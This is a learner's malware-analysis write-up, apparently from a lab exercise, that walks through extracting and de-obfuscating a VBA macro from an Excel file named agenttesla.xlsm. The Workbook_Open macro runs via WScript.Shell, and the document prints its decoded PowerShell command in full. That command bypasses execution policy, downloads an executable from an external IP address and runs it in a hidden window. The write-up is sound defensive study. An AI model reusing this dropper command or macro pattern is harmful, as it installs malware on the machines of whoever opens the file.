# File Analysis in REMnux: Malicious Excel Macro

## Objective

Analyse a suspicious Excel file, `agenttesla.xlsm`, on a Linux distribution used for malware analysis. Extract the VBA macro code. Then decode the hidden PowerShell command inside it.

## Tools Used

- REMnux
- oledump.py
- CyberChef (Find / Replace)

## What I Did

1. I listed the data streams in the file with oledump.py:

```bash
oledump.py agenttesla.xlsm
```

`Oledump.py` is a Python tool that analyses **OLE2** files. OLE2 files are commonly called Structured Storage or Compound File Binary Format. **OLE** stands for **Object Linking and Embedding**. An OLE2 file is a container that can store different pieces of data inside Microsoft Office documents, including potentially malicious macros.

The output listed streams A1 to A6. Stream A4 was `M 688 'VBA/ThisWorkbook'`.

The letter and numbers, such as A4, are called **data streams**. `VBA/ThisWorkbook` means: "Here is a part of the VBA project associated with this Excel workbook."

**VBA script** is code inside Microsoft Office documents that can automate tasks. Attackers can abuse it to execute malicious actions.

![oledump.py listing the data streams](../../assets/Pasted%20image%2020260813105204.png)

*Figure: oledump.py output listing streams A1 to A6, with A4 as VBA/ThisWorkbook.*

2. I selected stream 4:

```bash
oledump.py agenttesla.xlsm -s 4
```

The `-s` parameter is short for `-select`. The number 4 selects the data stream in the 4th place (`A4: M 688 'VBA/ThisWorkbook'`). The raw output was not readable.

![Raw stream 4 output](../../assets/Pasted%20image%2020260813105930.png)

*Figure: Raw hex output of stream 4, which is not readable as plain text.*

3. I decompressed the VBA macro:

```bash
oledump.py agenttesla.xlsm -s 4 --vbadecompress
```

With `--vbadecompress`, oledump automatically decompresses compressed VBA macros into a more readable format. The output showed `Attribute VB_Name = "ThisWorkbook"` and the start of `Private Sub Workbook_Open()`.

![Decompressed VBA macro](../../assets/Pasted%20image%2020260813110055.png)

*Figure: Decompressed VBA code showing ThisWorkbook attributes and the Workbook_Open subroutine.*

4. I read the full macro. It built a long string with `*` and `^` characters inserted between the real characters. It then removed them:

```vb
Sqtnew = Replace(Sqtnew, "*", "")
Sqtnew = Replace(Sqtnew, "^", "")
Set Mggcbnuad = CreateObject("WScript.Shell")
Set MggcbnuadExec = Mggcbnuad.Exec(Sqtnew)
```

![Obfuscated macro string](../../assets/Pasted%20image%2020260813110851.png)

*Figure: Macro code with an obfuscated PowerShell string, followed by Replace calls that remove the * and ^ characters.*

5. I cleaned the string in CyberChef with two Find / Replace operations. The first removed `^`. The second removed `*`. Both used global match and multiline matching.

![CyberChef Find and Replace cleaning the string](../../assets/Pasted%20image%2020260813110839.png)

*Figure: CyberChef Find / Replace removing ^ and * from the string to reveal the PowerShell command.*

The cleaned command was:

```powershell
powershell -WindowStyle hidden -executionpolicy bypass; $TempFile = [IO.Path]::GetTempFileName() | Rename-Item -NewName { $_ -replace 'tmp$', 'exe' } -PassThru; Invoke-WebRequest -Uri "http://193.203.203.67/rt/Doc-3737122pdf.exe" -OutFile $TempFile; Start-Process $TempFile;
```

## Findings

- The macro runs from `Workbook_Open()`, so it runs when the workbook is opened.
- The real command was hidden by inserting `*` and `^` characters. The macro removed them before execution.
- `-WindowStyle hidden` means the PowerShell window will not show to the user. The `-WindowStyle` parameter controls how the PowerShell window appears.
- `-executionpolicy bypass` means the execution policy is temporarily ignored, allowing any script to run without restriction. The `-executionpolicy` parameter allows you to override this policy.
- `$TempFile` stores the location of a temporary file, so the path does not have to be typed again. For example, `$TempFile = "C:\Temp\malware.bin"` stores that path in the variable.
- `Invoke-WebRequest` is commonly used for downloading files from the internet. `-Uri` specifies the URL of the web resource. Here, the script downloads `Doc-3737122pdf.exe` from `http://193.203.203.67/rt`.
- `-OutFile` specifies the local file where the downloaded content will be saved. Here, the file is saved to `$TempFile`.
- `Start-Process` executes the downloaded file stored in `$TempFile`.

## What I Learned

- oledump.py can list the streams inside an Office document and extract one stream.
- The `--vbadecompress` option makes compressed VBA macros readable.
- Attackers hide commands with extra characters and remove them at run time.
- CyberChef Find / Replace can clean an obfuscated string quickly.

## Conclusion

The Excel file contained a malicious macro. On open, it rebuilt a hidden PowerShell command. The command downloaded `Doc-3737122pdf.exe` from a remote server, saved it to a temporary file, and executed it with a hidden window.
